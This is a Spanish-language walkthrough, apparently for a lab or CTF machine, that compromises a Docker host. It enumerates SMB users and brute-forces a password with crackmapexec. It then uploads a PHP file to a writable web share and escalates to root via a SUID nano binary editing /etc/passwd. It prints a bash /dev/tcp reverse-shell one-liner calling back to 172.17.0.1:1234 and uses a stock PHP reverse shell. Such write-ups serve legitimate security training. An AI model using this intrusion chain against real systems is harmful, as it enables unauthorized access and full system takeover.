<img width="502" alt="image" src="https://github.com/user-attachments/assets/74364bc2-1ea0-4e80-8799-2a0123ab494a">

Realizamos un **nmap 172.17.0.2** y descubrimos los puertos **80,445 y 139**

<img width="334" alt="image" src="https://github.com/user-attachments/assets/78546d2e-f34d-43c1-af8a-f829bf20be42">

Viendo los puertos abiertos se me ocurre enumerar el contenido del puerto SMB **smbclient -L 172.17.0.2 -N**

<img width="440" alt="image" src="https://github.com/user-attachments/assets/21378b89-d20f-47f0-9cee-b727d4118278">

Observamos el directorio **html** pero no tenemos usuario de acceso, así que ante este inconveniente usaremos el comando **rpclient -U '' -N 172.17.0.2** ,donde obtenemos los siguientes usuarios.

<img width="166" alt="image" src="https://github.com/user-attachments/assets/8938561e-e044-449c-9a51-410594e30223">

Ahora nos queda probar hacer una fuerza bruta sobre estos dos usuarios, tras probar hydra y darme error, ya que el servicio no corre por la version 1 de smb, debemos usar **crackmapexec** de la siguiente forma **crackmapexec smb 172.17.0.2-u 'bob' -p /usr/share/wordlists/rockyou.txt** 


<img width="412" alt="image" src="https://github.com/user-attachments/assets/ca3ba6f8-b941-4c7a-9c1d-723d2e6e2c4b">


Ahora que tenemos el usuario y contraseña, vamos a ver donde tenemos permisos, para ello usaremos el comando **smbmap -H 172.17.0.2  -u bob -p star**


<img width="467" alt="image" src="https://github.com/user-attachments/assets/a502ec5a-8721-48b5-9e03-54e95835e1d8">

como vemos, solo tenemos permiso de lectura y escritura en el recurso **html**, para acceder haremos lo siguiente **smbclient -U bob%star //172.17.0.2/html**


<img width="323" alt="image" src="https://github.com/user-attachments/assets/747d07db-f28d-4e0e-8547-c324964a5c30">


Observamos que solo tenemos el index.html lo cúal entendemos que es la página que muestra por el puerto 80, así que viendo que tenemos permisos de lectura y escritura, tenemos dos opciones, que os dejo a continuación.

**OPCIÓN 1:** (subir un archivo .php para ejecutar comando y realizar la reverse shell)

<img width="156" alt="image" src="https://github.com/user-attachments/assets/5fd61c52-e2c1-4dd6-b725-d180025879bb">

y apartir de aqui hariamos una reverse shell, sustituyendo el **id** por lo siguiente **bash -c "bash -i >%26 /dev/tcp/172.17.0.1/1234 0>%26 1"**
tenemos que URL Encodearla, ya que la usaremos directamente en la web, yo suelo usar una web que se llama **urlencoder.org** aunque también podemos usar **burpsuite** para este cometido

<img width="311" alt="image" src="https://github.com/user-attachments/assets/4dbb014b-6f63-428d-afe5-35eb63f21421">

con la web urlencoder.org seria algo así.  

<img width="481" alt="image" src="https://github.com/user-attachments/assets/b2b2c5b4-e831-49d5-8a7d-fef7deea9638">

Tras sustituir el **id** por la reverse URL encodeada ya tendríamos acceso a la máquina (en la imagen tenemos la shell de kali con el acceso ganado y la ventana de firefox para que veas la reverse urlencodeada)

<img width="497" alt="image" src="https://github.com/user-attachments/assets/e428aea4-cc69-464a-aa58-463c8baabfa1">





**OPCIÓN 2:**
Si queremos podemos subir una reverse shell directamente, esto sería subiendo directamente el archivo que encontramos en **/usr/share/webshells/php/php-reverse-shell.php**, unicamente sustituyendo la ip y el puerto por el nuestro.

<img width="392" alt="image" src="https://github.com/user-attachments/assets/f82bad6d-023f-42b4-a225-38fc0156cd21">

ahora pondríamos nuestra kali en escucha **nc -lvnp 1234**

<img width="129" alt="image" src="https://github.com/user-attachments/assets/f9041792-6749-4c92-ac8a-48c18bae206b">

Ahora en el navegador iriamos a la url: **http://172.17.0.2/php-reverse-shell.php**, y ya tendríamos acceso a la máquina

<img width="487" alt="image" src="https://github.com/user-attachments/assets/92da1da7-7f84-4c69-a151-0fabb81b5607">


Como observamos somos el usuario www-data, lo que deberiamos cambiar de usuario por bob, para eso hacemos, **su bob** y ponemos la contraseña

<img width="200" alt="image" src="https://github.com/user-attachments/assets/49d8341d-0356-465a-80fd-6c76be8f0907">


Ahora haremos un **find / -perm -4000 2>/dev/null** para ver que binario podemos explotar para escalar privilegios.


<img width="293" alt="image" src="https://github.com/user-attachments/assets/789cb853-4482-40ba-bdcc-70eb82ac8138">


Como observamos tenemos el binario **nano** para explotar este binario haremos lo siguiente **./nano /etc/passwd** , con lo que aprovecharemos modificaremos el usuario root para iniciar sesión sin contraseña.

<img width="351" alt="image" src="https://github.com/user-attachments/assets/981513bf-181f-4b39-9803-d61a7c048708">

Ahora solo nos queda logearnos como usuario **root**, con **su root**

<img width="193" alt="image" src="https://github.com/user-attachments/assets/54350415-b278-44b8-9025-f1ecc5fae813">



















